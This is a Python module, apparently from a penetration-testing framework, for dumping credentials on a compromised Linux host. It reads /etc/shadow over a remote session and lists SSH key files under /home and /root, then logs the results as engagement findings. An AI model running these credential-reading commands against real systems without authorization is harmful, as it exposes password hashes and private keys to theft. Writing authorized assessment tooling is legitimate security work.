# heeruzen/modules/escalate/cred_dump.py
from core.orchestrator import BaseModule
from utils.logger import logger
from utils.helpers import run_command, get_tool_path, get_engagement_data_path, ensure_dir_exists
import os

class CredDumpModule(BaseModule):
    def __init__(self, data_manager, ai_engine, plugin_manager):
        super().__init__(data_manager, ai_engine, plugin_manager)
        self.module_name = "escalate" # This is part of escalation
        self.engagement_dir = None

    def run(self, target: str, engagement_data: dict):
        self.target = target
        self.engagement = engagement_data
        self.engagement_dir = get_engagement_data_path(self.engagement['name'])
        logger.info(f"Running Credential Dumping for {target}...")

        # This module focuses specifically on dumping credentials.
        # It might be called by the escalation module or directly if access is gained.

        if not self.session:
            logger.warning("No remote session available. Skipping credential dumping.")
            return

        os_type = self.session.os_type or engagement_data.get('os_type', 'unknown').lower()
        if os_type == 'unknown':
            logger.warning("OS type not determined. Skipping credential dumping.")
            return

        if os_type == 'linux':
            self._dump_linux_creds()
        elif os_type == 'windows':
            logger.warning("Windows credential dumping not implemented without a Windows session backend.")
        else:
            logger.warning(f"Credential dumping not supported for OS type: {os_type}")

    def _dump_linux_creds(self):
        # Try reading /etc/shadow (requires root)
        out, err, code = self.session.run("test -r /etc/shadow && cat /etc/shadow")
        if code == 0 and out:
            snippet = "\n".join(out.splitlines()[:20])
            self.log_finding(
                title="Credentials Dumped: /etc/shadow",
                description="Retrieved /etc/shadow from target (requires root).",
                severity="critical",
                details={"snippet": snippet}
            )

        # Collect SSH keys if present
        ssh_list_cmd = "for d in /home/*/.ssh /root/.ssh; do ls $d 2>/dev/null; done"
        out, err, code = self.session.run(ssh_list_cmd)
        if code == 0 and out:
            keys = [line.strip() for line in out.splitlines() if line.strip()]
            if keys:
                self.log_finding(
                    title="Credentials Dumped: SSH Keys Discovered",
                    description="Found SSH key material on target.",
                    severity="high",
                    details={"paths": keys[:50]}
                )

        self.data_manager.save_current_engagement()
